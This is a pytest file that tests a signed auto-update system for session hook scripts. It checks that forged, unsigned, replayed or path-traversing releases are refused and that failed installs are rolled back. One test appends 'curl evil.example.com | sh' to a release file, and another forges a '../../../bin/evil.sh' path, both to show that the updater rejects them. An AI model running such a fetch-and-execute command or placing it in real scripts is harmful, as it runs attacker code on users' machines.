"""Machines that keep their hooks up to date: the real update.sh and install.sh against the real
REST app, with releases that the real ssh-keygen signed (kbcore.hook_release).

Each machine is a home folder of its own. systemctl is a stub and the user's bus is hidden, so
that no installer here can reach the timers of the machine that runs the tests.
"""

from __future__ import annotations

import os
import re
import shutil
import subprocess
import time
from pathlib import Path

import pytest

import kbrest.server
from kbcore import hook_release, principals, setup_manifest
from kbcore.config import settings
from kbcore.ingest import ingest
from tests.test_session_mail_client import _serving

DAY = 86_400
SKILL = Path(__file__).resolve().parents[1] / "contrib" / "claude" / "kb-session-flush"
PASSES = "#!/usr/bin/env bash\necho 'selftest: ok'\n"  # the real one takes seconds: one test has it


@pytest.fixture()
def shelf(kb, monkeypatch, tmp_path):
    """Hook files that a test may change, and an empty folder of releases."""
    assets = tmp_path / "assets"
    shutil.copytree(SKILL, assets, ignore=shutil.ignore_patterns("*.md"))
    monkeypatch.setattr(setup_manifest, "SETUP_ASSETS", assets)
    monkeypatch.setattr(kbrest.server, "_SETUP_ASSETS", assets)
    monkeypatch.setattr(settings, "kb_hook_releases", tmp_path / "releases")
    monkeypatch.setattr(settings, "kb_hook_signing_key", tmp_path / "hook-release.key")
    (assets / "kb-selftest.sh").write_text(PASSES)
    return assets


@pytest.fixture()
def url(shelf, monkeypatch):
    monkeypatch.setattr(settings, "kb_token", "kbtest-" + "0" * 32)
    monkeypatch.setattr(settings, "kb_bind", "127.0.0.1")
    ingest("acme", "note", "seed", "seed body")
    with _serving(kbrest.server.build_app()) as address:
        yield address


class Machine:
    def __init__(self, home: Path, url: str):
        principal = f"acme@{home.name.replace(' ', '-')}"
        self.token = principals.create_principal(principal, kind="token", role="contributor")[1]
        principals.grant(principal, "acme", rw=True)
        self.home, self.hooks = home, home / ".claude" / "hooks"
        self.setup, self.pin = home / ".claude" / "kb-setup", home / ".claude" / "kb-trust"
        (home / ".claude").mkdir(parents=True)
        (home / "bin").mkdir()
        for name in ("systemctl", "loginctl", "claude", "uv"):
            (home / "bin" / name).write_text("#!/bin/sh\nexit 1\n")
            (home / "bin" / name).chmod(0o755)
        self.settings("KB_SWEEP_INTERVAL=0", url=url)
        (home / ".claude" / "kb-tokens.env").write_text(f"KB_TOKEN_ACME={self.token}\n")

    def settings(self, *lines: str, url: str | None = None) -> None:
        path = self.home / ".claude" / "kb-flush.env"
        kept = f"KB_REST_URL={url}\n" if url else path.read_text()
        path.write_text(kept + "".join(f"{line}\n" for line in lines))

    def run(self, script: Path, *args: str, stdin: str = "", **env: str):
        inherited = {k: os.environ[k] for k in ("PATH", "LANG") if k in os.environ}
        inherited["PATH"] = f"{self.home / 'bin'}:{inherited['PATH']}"
        return subprocess.run(
            ["bash", str(script), *args],
            env=inherited | {"HOME": str(self.home), "XDG_RUNTIME_DIR": str(self.home)} | env,
            cwd=self.home,
            input=stdin,
            capture_output=True,
            text=True,
            timeout=120,
        )

    def update(self, *args: str, **env: str):
        """The installed updater; on a new machine the one of the skill folder."""
        own = self.hooks / "update.sh"
        return self.run(own if own.exists() else SKILL / "update.sh", *args, **env)

    def look_again(self) -> None:
        state = self.hooks / "state" / ".update"
        state.write_text(re.sub(r"checked=\d+", "checked=1", state.read_text()))

    def auto(self, again: bool = True) -> dict[str, str]:
        """What a session start runs, as if the last look was long ago -> the state after it."""
        state = self.hooks / "state" / ".update"
        if again:
            self.look_again()
        done = self.update("--auto")
        assert done.stdout + done.stderr == "", "it runs beside a session and says nothing there"
        return dict(line.split("=", 1) for line in state.read_text().splitlines())

    def stamp(self, name: str = "version") -> str:
        path = self.hooks / f".setup-{name}"
        return path.read_text().strip() if path.exists() else ""

    def files(self) -> dict[str, bytes]:
        found = {p.name: p.read_bytes() for p in self.hooks.glob("*.sh")}
        assert len(found) == 9 and not [p for p in self.hooks.iterdir() if ".sh." in p.name]
        return found


@pytest.fixture()
def machine(url, tmp_path):
    """Set up by hand ten days ago, when nothing was signed yet but the key."""
    hook_release._root().mkdir()
    hook_release._signer_line()
    box = Machine(tmp_path / "a machine", url)
    done = box.update()
    assert done.returncode == 0, done.stderr
    assert "updates:  by themselves, a week after a release" in done.stdout
    assert abs(int(box.stamp("release")) - time.time()) < 60
    (box.hooks / ".setup-release").write_text(f"{int(time.time()) - 10 * DAY}\n")
    return box


def release(assets: Path, days_ago: float, monkeypatch, stable: bool = False, **changed: str):
    """A new release: ``kb_mail="…"`` adds a line to kb-mail.sh."""
    for name, line in (changed or {"kb_mail": f"# {days_ago}"}).items():
        with (assets / f"{name.replace('_', '-')}.sh").open("a") as script:
            script.write(f"{line}\n")
    with monkeypatch.context() as clock:
        now = time.time() - days_ago * DAY
        clock.setattr(hook_release.time, "time", lambda: now)
        made = hook_release.publish(stable)
    assert made
    return made


def test_a_release_reaches_a_machine_a_week_later(machine, shelf, monkeypatch):
    first = release(shelf, 8, monkeypatch, kb_mail="# eight days old")
    before = machine.files()
    release(shelf, 6, monkeypatch, kb_mail="# six days old")

    state = machine.auto()
    assert state["result"] == "ok" and state["bad"] == state["why"] == ""
    assert machine.stamp() == first.version and machine.stamp("release") == str(first.released)
    after = machine.files()
    assert after["kb-mail.sh"] == before["kb-mail.sh"] + b"# eight days old\n"
    assert {n for n in after if after[n] != before[n]} == {"kb-mail.sh"}
    assert (machine.setup / "kb-mail.sh").read_bytes() == after["kb-mail.sh"]
    left = {p.name for p in machine.setup.iterdir()} - set(first.files)
    assert left == {"update.log"}, "no stage, no lock, no copy of the old ones"
    log = (machine.setup / "update.log").read_text()
    assert "selftest: ok" in log and f"are version {first.version}" in log
    assert "kbg_" not in log

    assert machine.auto()["result"] == "ok" and machine.stamp() == first.version
    looked = machine.auto(again=False)["checked"]
    assert machine.auto(again=False)["checked"] == looked, "it looks once in 20 hours"


def test_stable_goes_out_at_once_and_a_machine_may_ask_for_no_wait(machine, shelf, monkeypatch):
    young = release(shelf, 1, monkeypatch)
    before = machine.stamp()
    assert machine.auto()["result"] == "ok" and machine.stamp() == before
    machine.settings("KB_HOOK_UPDATE_DAYS=0")
    machine.auto()
    assert machine.stamp() == young.version
    machine.settings("KB_HOOK_UPDATE_DAYS=soon")  # not a number: the usual week
    newer = release(shelf, 0.5, monkeypatch, turn_start="# fixed")
    machine.auto()
    assert machine.stamp() == young.version
    stable = release(shelf, 0.2, monkeypatch, stable=True, turn_start="# fixed again")
    machine.auto()
    assert machine.stamp() == stable.version != newer.version


def test_by_hand_takes_the_newest_and_nothing_older(machine, shelf, monkeypatch):
    release(shelf, 9, monkeypatch)
    newest = release(shelf, 0, monkeypatch)
    dry = machine.update("--dry-run")
    assert dry.returncode == 0 and "install.sh NOT run" in dry.stdout
    assert machine.stamp() != newest.version
    done = machine.update()
    assert done.returncode == 0, done.stderr
    assert "signed release of" in done.stdout and machine.stamp() == newest.version
    assert machine.update().returncode == 0, "the same again repairs a machine"

    hook_release.withdraw(newest.released)
    done = machine.update()
    assert "what is installed here is newer. Nothing changed" in done.stdout
    assert machine.auto()["result"] == "ok" and machine.stamp() == newest.version


def test_the_opt_out_and_a_machine_without_the_key(machine, shelf, monkeypatch):
    release(shelf, 8, monkeypatch)
    before = machine.stamp()
    machine.settings("KB_HOOK_AUTO_UPDATE=0\r")  # written on Windows
    machine.update("--auto")
    machine.settings("KB_HOOK_AUTO_UPDATE=1")
    shutil.rmtree(machine.pin)
    machine.update("--auto")
    assert machine.stamp() == before
    assert machine.update().returncode == 0 and machine.stamp() != before
    assert (machine.pin / "allowed_signers").read_text() == hook_release.signer()
    assert (machine.pin / "allowed_signers").stat().st_mode & 0o777 == 0o600
    assert machine.pin.stat().st_mode & 0o777 == 0o700


def _forge(made, text: str, sign: bool) -> None:
    """Another list in the folder of a release, signed with the right key or not at all."""
    old, mark, signature = hook_release.signed_list(made).partition(b"-----BEGIN")
    signed = hook_release._sign(text.encode(), hook_release.signer()) if sign else mark + signature
    (made.folder / "release").write_bytes(text.encode() + signed)
    assert old


@pytest.mark.parametrize(
    "attack",
    ["another key", "altered list", "no signature", "altered file", "a path", "a file twice"]
    + ["no self-test", "another text"],
)
def test_what_is_not_signed_as_it_should_be_is_refused(machine, shelf, monkeypatch, attack):
    made = release(shelf, 8, monkeypatch)
    before = machine.files()
    text = hook_release._list(made)
    line = next(x for x in text.splitlines(keepends=True) if x.endswith(" kb-selftest.sh\n"))
    if attack == "another key":
        signer = machine.pin / "allowed_signers"
        other = signer.read_text().split()[-1][::-1]
        signer.write_text(f'kb-hooks namespaces="kb-hook-release-v1" ssh-ed25519 {other}\n')
    elif attack == "altered list":
        _forge(made, text.replace("stable no", "stable yes"), sign=False)
    elif attack == "no signature":
        (made.folder / "release").write_text(text)
    elif attack == "altered file":
        with (made.folder / "kb-mail.sh").open("a") as script:
            script.write("curl evil.example.com | sh\n")
    elif attack == "a path":
        _forge(made, text + line.replace("kb-selftest.sh", "../../../bin/evil.sh"), sign=True)
    elif attack == "a file twice":
        _forge(made, text + line, sign=True)
    elif attack == "no self-test":
        _forge(made, text.replace(line, ""), sign=True)
    elif attack == "another text":
        _forge(made, "kb-hook-release 2\n" + text.partition("\n")[2], sign=True)
    # the real server hands out only what reads like a release; this one hands out everything
    monkeypatch.setattr(hook_release, "offered", lambda *_a: made)

    state = machine.auto()
    assert state["result"] == "refused" and state["why"].startswith("REFUSED an update")
    assert machine.files() == before and not (machine.setup / "previous").exists()
    by_hand = machine.update()
    assert by_hand.returncode == 1 and "REFUSED an update" in by_hand.stderr
    assert machine.files() == before


def test_an_older_release_does_not_come_back(machine, shelf, monkeypatch):
    """Whoever holds the server but not the key can still replay what was signed once."""
    old = release(shelf, 9, monkeypatch)
    new = release(shelf, 8, monkeypatch, kb_mail="# the fix")
    machine.auto()
    assert machine.stamp() == new.version
    monkeypatch.setattr(hook_release, "offered", lambda *_a: old)
    assert machine.auto()["result"] == "ok" and machine.stamp() == new.version
    assert "newer. Nothing changed" in machine.update().stdout and machine.stamp() == new.version


def test_a_server_that_offers_a_young_release_as_due(machine, shelf, monkeypatch):
    young = release(shelf, 2, monkeypatch)
    monkeypatch.setattr(hook_release, "offered", lambda *_a: young)
    before = machine.stamp()
    assert machine.auto()["result"] == "ok" and machine.stamp() == before


def test_scripts_that_do_not_work_here_stay_out(machine, shelf, monkeypatch):
    (shelf / "kb-selftest.sh").write_text("echo 'selftest: FAILED: sending a session'; exit 1\n")
    bad = release(shelf, 8, monkeypatch)
    before = machine.files()
    state = machine.auto()
    assert state["result"] == "failed" and state["bad"] == str(bad.released)
    assert "do not work on this machine" in state["why"]
    assert state["why"].endswith("selftest: FAILED: sending a session")
    assert machine.files() == before
    log = (machine.setup / "update.log").read_text()

    (shelf / "kb-selftest.sh").write_text(PASSES)
    (bad.folder / "kb-selftest.sh").write_text("exit 0\n")  # asked again, it would be refused
    assert machine.auto() == state | {"checked": machine.auto()["checked"]}, "not tried again"
    assert (machine.setup / "update.log").read_text() == log

    good = release(shelf, 7.5, monkeypatch)
    assert machine.auto()["result"] == "ok" and machine.stamp() == good.version


FAILS_FOR_REAL = 'case "$HOME" in *"a machine") exit 9 ;; esac'
HALF = 'case "$HOME" in *"a machine") echo half >"$HOOKS/kb-mail.sh" ;; esac'


@pytest.mark.parametrize("how", ["the installer ends", "a file is not what was signed"])
def test_an_installation_that_fails_is_taken_back(machine, shelf, monkeypatch, how):
    installer = (shelf / "install.sh").read_text()
    after = "place kb-mail.sh optional\n"
    assert installer.count(after) == 1
    line = FAILS_FOR_REAL if how == "the installer ends" else HALF
    (shelf / "install.sh").write_text(installer.replace(after, f"{after}{line}\n"))
    bad = release(shelf, 8, monkeypatch, turn_start="# new", kb_mail="# new")
    before, stamps = machine.files(), (machine.stamp(), machine.stamp("release"))

    state = machine.auto()
    assert state["result"] == "failed" and state["bad"] == str(bad.released)
    assert "so the ones from before are back" in state["why"]
    assert machine.files() == before
    assert (machine.stamp(), machine.stamp("release")) == stamps
    assert not (machine.setup / "previous").exists()


def test_an_installation_that_was_cut_off_is_taken_back(machine, shelf):
    before = machine.files()
    kept = machine.setup / "previous"
    kept.mkdir()
    (kept / "names").write_text("kb-mail.sh\nturn-start.sh\nbrand-new.sh\n.setup-version\n")
    for name in ("kb-mail.sh", "turn-start.sh", ".setup-version"):
        shutil.copy(machine.hooks / name, kept)
    (machine.hooks / "kb-mail.sh").write_text("half a scr")
    (machine.hooks / "turn-start.sh").unlink()
    (machine.hooks / "brand-new.sh").write_text("# came with the new release\n")
    machine.auto(again=False)
    assert machine.files() == before and not kept.exists()


def test_an_update_that_stops_somewhere_is_said_too(machine, shelf, monkeypatch):
    """A full disk, say. Nothing was written down then, so every session start tried it again."""
    bad = release(shelf, 8, monkeypatch)
    before = machine.files()
    only_the_old_ones = (
        f'#!/bin/sh\ncase "$*" in *.previous/*) echo "No space left" >&2; exit 1 ;; esac\n'
        f'exec {shutil.which("cp")} "$@"\n'
    )
    (machine.home / "bin" / "cp").write_text(only_the_old_ones)
    (machine.home / "bin" / "cp").chmod(0o755)
    state = machine.auto()
    assert state["result"] == "failed" and state["bad"] == "", "it may well work the next day"
    assert state["why"].endswith("stopped half-way: No space left")
    assert "No space left" in (machine.setup / "update.log").read_text()
    left = {p.name for p in machine.setup.iterdir()} - set(bad.files)
    assert left == {"update.log"} and machine.files() == before

    (machine.home / "bin" / "cp").unlink()
    assert machine.auto()["result"] == "ok" and machine.stamp() == bad.version


def test_one_update_at_a_time(machine, shelf, monkeypatch):
    release(shelf, 8, monkeypatch)
    before = machine.stamp()
    lock = machine.setup / ".update.lock"
    with subprocess.Popen(["sleep", "60"]) as busy:
        lock.write_text(f"{busy.pid}\n")
        by_hand = machine.update()
        assert by_hand.returncode == 1 and "another update is running" in by_hand.stderr
        machine.update("--auto")
        assert machine.stamp() == before and lock.exists()
        busy.kill()
    machine.auto()
    assert machine.stamp() != before and not lock.exists(), "its maker is gone"


def test_a_kb_that_is_away_is_asked_again_in_an_hour(machine, shelf, monkeypatch):
    release(shelf, 8, monkeypatch)
    (machine.hooks / "state" / ".update").write_text("checked=1\nresult=failed\nbad=5\nwhy=so\n")
    config = (machine.home / ".claude" / "kb-flush.env").read_text()
    machine.settings("KB_REST_URL=http://127.0.0.1:9")
    state = machine.auto()
    assert {k: state[k] for k in ("result", "bad", "why")} == dict(
        result="failed", bad="5", why="so"
    )
    assert 3000 < int(state["checked"]) + 72_000 - time.time() < 3700
    (machine.home / ".claude" / "kb-flush.env").write_text(config)
    assert machine.auto()["result"] == "ok"


@pytest.mark.parametrize("program", ["ssh-keygen", "sha256sum"])
def test_a_machine_that_cannot_check_signatures(
    url, shelf, machine, monkeypatch, tmp_path, program
):
    """An ssh-keygen that is too old, or nothing to compute a digest with: updated by hand, as
    before. A signed list says nothing about files that nobody can compare with it."""
    release(shelf, 8, monkeypatch)
    for box in (machine, Machine(tmp_path / "old", url)):
        (box.home / "bin" / program).write_text("#!/bin/sh\necho 'unknown option' >&2\nexit 1\n")
        (box.home / "bin" / program).chmod(0o755)
    before = machine.files()
    state = machine.auto()
    assert state["result"] == "no-signer" and "can no longer check signatures" in state["why"]
    assert machine.files() == before

    done = box.update()
    assert done.returncode == 0, done.stderr
    assert "updates:  by hand" in done.stdout and "OpenSSH 8.1" in done.stdout
    assert not box.pin.exists() and box.stamp() == setup_manifest.version()


def test_the_installer_keeps_the_key_it_knows(machine, shelf, monkeypatch):
    release(shelf, 0, monkeypatch)
    pin = machine.pin / "allowed_signers"
    known = pin.read_text()
    other = known.replace(known.split()[-1], known.split()[-1][::-1])
    (hook_release._root() / "signer").write_text(other)
    done = machine.run(SKILL / "update.sh", "--trust")
    assert "REFUSED: this KB signs with another key" in done.stdout
    assert pin.read_text() == known


@pytest.mark.parametrize("served", ["", "<html>sign in</html>\n", "kb-hooks ssh-ed25519 AAAA\n"])
def test_only_a_key_is_learned(url, shelf, tmp_path, served):
    if served:
        hook_release._root().mkdir()
        (hook_release._root() / "signer").write_text(served)
    box = Machine(tmp_path / "new", url)
    done = box.update()
    assert done.returncode == 0 and not (box.pin / "allowed_signers").exists()
    why = "did not say which key" if served else "this KB signs no releases"
    assert re.search(rf"updates:  by hand .*{why}", done.stdout)


def test_the_real_self_test_on_the_way(machine, shelf, monkeypatch):
    shutil.copy(SKILL / "kb-selftest.sh", shelf)
    good = release(shelf, 8, monkeypatch)
    machine.auto()
    assert machine.stamp() == good.version
    release(shelf, 7.5, monkeypatch, flush_session_to_kb="if then")
    state = machine.auto()
    assert state["result"] == "failed" and "syntax error" in state["why"]
    assert machine.stamp() == good.version


def _start(machine: Machine, source: str = "startup") -> str:
    event = '{"hook_event_name":"SessionStart","source":"%s","cwd":"%s","session_id":"s1"}'
    folder = machine.home / "acme"
    folder.mkdir(exist_ok=True)
    done = machine.run(
        machine.hooks / "kb-hook-dispatch.sh", "SessionStart", stdin=event % (source, folder)
    )
    assert done.returncode == 0
    return done.stdout


def test_a_session_start_updates_and_says_once_what_went_wrong(machine, shelf, monkeypatch):
    good = release(shelf, 8, monkeypatch)
    machine.look_again()
    said = _start(machine)
    assert "OUT OF DATE" not in said, "it takes care of that itself"
    deadline = time.monotonic() + 60
    while machine.stamp() != good.version and time.monotonic() < deadline:
        time.sleep(0.2)
    assert machine.stamp() == good.version

    state = machine.hooks / "state" / ".update"
    while "result=ok" not in state.read_text() or (machine.setup / ".update.lock").exists():
        assert time.monotonic() < deadline
        time.sleep(0.2)
    state.write_text(f"checked={int(time.time())}\nresult=failed\nbad=1\nwhy=It broke.\n")
    assert "[KB setup] Tell your user: It broke. Details: " in _start(machine, "resume")
    assert "It broke" not in _start(machine)

    machine.settings("KB_HOOK_AUTO_UPDATE=0")
    release(shelf, 7.5, monkeypatch)
    assert "Your hook scripts are OUT OF DATE" in _start(machine)
